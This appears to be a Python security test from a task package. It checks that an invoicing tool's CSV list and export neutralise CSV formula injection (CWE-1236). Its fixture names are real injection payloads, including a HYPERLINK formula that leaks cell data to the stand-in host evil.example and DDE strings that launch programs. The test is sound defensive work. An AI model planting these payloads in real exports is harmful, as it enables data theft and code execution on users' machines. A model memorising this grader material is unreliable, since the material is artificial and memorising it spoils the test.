# CWE-1236 CSV (formula) injection: finance opens CSV reports in spreadsheet programs, and customer names come from
# self-service sign-up. Bad outcome: a cell of `list --format csv` or of a csv export starts with = + - @, tab or
# carriage return, so the spreadsheet evaluates it as a formula. The name must still be readable in the cell
# (OWASP: prefix such cells with a single quote; a space prefix or dropping the leading trigger characters also
# passes, since only the absence of a formula cell is the security outcome).
import csv
import io
import os
import re

from _report import Sandbox, check

NAMES = [
    '=HYPERLINK("http://evil.example/?d="&A1,"Pay here")',
    "+SUM(1+1)*cmd|' /C calc'!A0",
    "-2+3+cmd|' /C notepad'!A0",
    "@SUM(1,1)",
    "\t=1+1",
    "\r=1+1",
    "=1+1\nsecond line",
]
customers = [(i + 1, name, f"c{i}@evil.example") for i, name in enumerate(NAMES)]
invoices = [(f"FV/2026/{i + 1:04d}", i + 1, f"2026-04-{i + 1:02d}", f"2026-04-{i + 15:02d}", "sent", 1000 + i, "PLN")
            for i in range(len(NAMES))]
by_number = {number: NAMES[cid - 1] for number, cid, *_ in invoices}

TRIGGERS = ("=", "+", "-", "@", "\t", "\r")


def squash(text):
    """Whitespace and control characters dropped: a tool may flatten line breaks or tabs inside a cell."""
    return re.sub(r"[\s\x00-\x1f]", "", text)


def inspect(text, where):
    rows = list(csv.reader(io.StringIO(text, newline="")))
    check(rows, f"{where} printed no csv")
    header = rows[0]
    check("customer" in header and "number" in header, f"{where} csv header is {header}")
    seen = set()
    for row in rows[1:]:
        cells = dict(zip(header, row))
        name = by_number.get(cells.get("number"))
        if name is None:
            continue
        seen.add(cells["number"])
        for column, cell in cells.items():
            check(not cell.startswith(TRIGGERS), f"{where}: the {column} cell {cell!r} would run as a spreadsheet formula")
        check(squash(name).lstrip("=+-@") in squash(cells["customer"]),
              f"{where}: the customer {name!r} became {cells['customer']!r}")
    check(seen == set(by_number), f"{where} lacks invoices: {sorted(set(by_number) - seen)}")


with Sandbox(customers, invoices) as sb:
    code, out, err = sb.run("list", "--format", "csv")
    check(code == 0, f"list --format csv exited {code}: {err.strip()[-300:]}")
    inspect(out, "list --format csv")
    code, out, err = sb.run("export", "--output", "formulas.csv")
    check(code == 0, f"export exited {code}: {err.strip()[-300:]}")
    with open(os.path.join(sb.reports, "formulas.csv"), encoding="utf-8-sig", newline="") as handle:
        inspect(handle.read(), "the csv export")
print("ok")
